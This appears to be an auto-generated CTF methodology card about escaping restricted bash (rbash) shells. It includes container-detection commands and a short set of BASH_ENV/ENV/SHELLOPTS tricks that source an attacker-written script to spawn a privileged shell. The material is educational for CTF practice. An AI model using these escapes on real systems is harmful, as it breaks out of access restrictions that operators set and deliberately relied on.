# CTF Misc - Bash Jails & Restricted Shells - 2024 Hardening Note — rbash Is NOT a Security Boundary

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-79F553FF3F20B66D`
> Repository: ljagiello/ctf-skills
> Original path: ctf-misc/bashjails.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-misc/bashjails.md#2024-hardening-note-rbash-is-not-a-security-boundary
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

Reality: rbash (restricted bash) is a *usability* feature, not a security boundary. Challenges and real deployments that rely on rbash alone are trivially bypassed via environment vectors and container escapes.

## Concept

Apply the documented 2024 Hardening Note — rbash Is NOT a Security Boundary technique when a challenge shows the same pattern.

## Objective

Apply the documented 2024 Hardening Note — rbash Is NOT a Security Boundary technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 2/2 snippets parsed; none executed.

## Indicators

- Reality: rbash (restricted bash) is a *usability* feature, not a security boundary. Challenges and real deployments that rely on rbash alone are trivially bypassed via environment
- 2024 Hardening Note — rbash Is NOT a Security Boundary

## Tools

docker

## Phases

### analysis: Recognize 2024 Hardening Note — rbash Is NOT a Security Boundary

Reality: rbash (restricted bash) is a *usability* feature, not a security boundary. Challenges and real deployments that rely on rbash alone are trivially bypassed via environment vectors and container escapes.

### exploitation: 2024 Hardening Note — rbash Is NOT a Security Boundary

Apply the documented 2024 hardening note — rbash is not a security boundary technique with challenge-specific parameters and inspect the result.

```bash
ls -la /.dockerenv           # Docker marker
cat /proc/self/cgroup        # "docker" / "kubepods" / "containerd" entries
cat /proc/self/mountinfo | grep -q overlay && echo "container overlayfs"
# seccomp profile active?
grep -i seccomp /proc/self/status
cat /proc/self/seccomp 2>/dev/null || grep Seccomp /proc/self/status
```

### analysis: 2024 Hardening Note — rbash Is NOT a Security Boundary (implementation 2)

Apply the documented 2024 hardening note — rbash is not a security boundary technique with challenge-specific parameters and inspect the result.

```bash
# If `env` or any command with VAR= prefix is allowed:
BASH_ENV=/tmp/pwn.sh bash -c 'allowed_file'
# /tmp/pwn.sh runs before the command: e.g. echo 'bash -p' > /tmp/pwn.sh
# NOTE: BASH_ENV is only sourced by non-interactive bash subshells, so the
# wrapped command must actually invoke bash (bash -c '...'); a non-bash
# binary such as `cat` never sources BASH_ENV.

# Variant via ENV (POSIX sh) and SHELLOPTS:
ENV=/tmp/pwn.sh sh -c 'allowed_cmd'
SHELLOPTS=xtrace BASH_ENV=/tmp/pwn.sh bash -c 'allowed_cmd'

# General bypass:
VAR=value allowed-cmd   # VAR propagates as env; BASH_ENV/ENV triggers source on shell init
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-misc/bashjails.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-misc/bashjails.md#2024-hardening-note-rbash-is-not-a-security-boundary

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
